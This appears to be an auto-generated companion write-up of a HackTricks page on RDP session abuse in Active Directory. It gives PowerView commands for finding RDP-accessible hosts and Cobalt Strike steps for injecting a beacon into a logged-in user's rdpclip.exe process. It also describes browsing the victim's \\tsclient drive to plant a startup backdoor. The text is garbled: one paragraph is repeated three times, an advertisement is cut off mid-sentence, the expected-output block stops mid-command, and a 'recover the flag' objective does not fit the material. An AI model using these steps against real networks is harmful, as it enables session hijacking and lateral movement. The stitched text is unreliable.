# RDP Sessions Abuse

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6337DDDBBDA64BD0`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/rdp-sessions-abuse.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/rdp-sessions-abuse.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

If the external group has RDP access to any computer in the current domain, an attacker could compromise that computer and wait for him. Once that user has accessed via RDP, the attacker can pivot to that users session and abuse its permissions in the external domain. Check other ways to steal sessions with other tools in this page.

## Concept

If the external group has RDP access to any computer in the current domain, an attacker could compromise that computer and wait for him. Once that user has accessed via RDP, the attacker can pivot to that users session and abuse its permissions in the external domain. Check other ways to steal sessions with other tools in this page.

## Objective

Reproduce the documented solution for RDP Sessions Abuse and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- RDP Process Injection
- RDPInception

## Tools

bloodhound

## Phases

### exploitation: RDP Process Injection

If the external group has RDP access to any computer in the current domain, an attacker could compromise that computer and wait for him. Once that user has accessed via RDP, the attacker can pivot to that users session and abuse its permissions in the external domain. Check other ways to steal sessions with other tools in this page.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## lets find where they could access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

### analysis: RDPInception

If a user access via RDP into a machine where an attacker is waiting for him, the attacker will be able to inject a beacon in the RDP session of the user and if the victim mounted his drive when accessing via RDP, the attacker could access it. In this case you could just compromise the victims original computer by writing a backdoor in the statup folder. Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your com

**Expected:** # Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\t

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/rdp-sessions-abuse.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/rdp-sessions-abuse.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
